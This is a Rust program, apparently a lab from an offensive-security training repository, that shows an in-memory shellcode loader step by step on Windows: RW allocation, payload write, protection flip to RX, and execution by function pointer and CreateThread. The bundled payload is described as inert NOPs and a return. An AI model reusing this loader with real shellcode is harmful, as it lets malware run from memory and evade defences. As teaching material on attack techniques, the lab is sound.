// Author: Sagar Biswas (@SagarBiswas-MultiHAT)
// Repository: https://github.com/SagarBiswas-MultiHAT/The-BlackHAT-roadmap
// SPDX-License-Identifier: MIT

//! Lab 02: Offensive Rust In-Memory Loader
//!
//! Demonstrates the full W^X memory lifecycle: allocate RW, write payload,
//! flush instruction cache, transition to RX, execute, and release.

use offensive_rust_loader::{StagedMemory, CONTROLLED_PAYLOAD, PAGE_EXECUTE_READ, PAGE_READWRITE};

fn main() {
    println!("[*] The BlackHAT Roadmap - Lab 02: Offensive Rust Loader\n");

    // This fixed x86-64 sample is intentionally side-effect free: five NOPs,
    // XOR EAX,EAX, and RET. It is suitable for an isolated local lab.
    let payload = CONTROLLED_PAYLOAD;

    // ---- Stage 1: Allocate RW memory (never allocate as RWX directly) ----
    let staged = StagedMemory::allocate(payload.len())
        .expect("[-] VirtualAlloc failed");
    println!(
        "[+] Stage 1: Allocated RW region at {:?} ({} bytes requested)",
        staged.base_ptr(),
        staged.region_size(),
    );

    // ---- Stage 2: Verify initial protection is PAGE_READWRITE ----
    staged
        .verify_protection(PAGE_READWRITE)
        .expect("[-] Initial protection mismatch");
    println!("[+] Stage 2: Verified PAGE_READWRITE (0x{PAGE_READWRITE:02X})");

    // ---- Stage 3: Copy payload into staged region ----
    staged.write(&payload).expect("[-] Write failed");
    println!("[+] Stage 3: Payload written ({} bytes)", payload.len());

    // ---- Stage 4: Flush CPU instruction cache ----
    staged.flush_icache().expect("[-] FlushInstructionCache failed");
    println!("[+] Stage 4: Instruction cache flushed");

    // ---- Stage 5: Transition protection RW -> RX ----
    let old_protect = staged.protect_rx().expect("[-] VirtualProtect failed");
    println!(
        "[+] Stage 5: Protection flipped: 0x{old_protect:02X} (RW) -> 0x{PAGE_EXECUTE_READ:02X} (RX)"
    );

    // ---- Stage 6: Verify protection is now PAGE_EXECUTE_READ ----
    staged
        .verify_protection(PAGE_EXECUTE_READ)
        .expect("[-] RX protection mismatch");
    println!("[+] Stage 6: Verified PAGE_EXECUTE_READ (0x{PAGE_EXECUTE_READ:02X})");

    // ---- Stage 7a: Execute via direct function pointer (inline) ----
    println!("\n[*] Stage 7a: Dispatching via inline function pointer...");
    unsafe {
        staged
            .execute_inline()
            .expect("[-] Inline execution failed");
    }
    println!("[+] Inline execution returned cleanly");

    // ---- Stage 7b: Execute via CreateThread ----
    println!("[*] Stage 7b: Dispatching via CreateThread...");
    let exit_code = unsafe {
        staged.execute_thread().expect("[-] Thread execution failed")
    };
    println!("[+] Thread exited with code: {exit_code}");

    // ---- Stage 8: Release virtual memory ----
    staged.release().expect("[-] VirtualFree failed");
    println!("[+] Stage 8: Virtual memory released");

    println!("\n[+] Full W^X lifecycle completed without exceptions.");
}
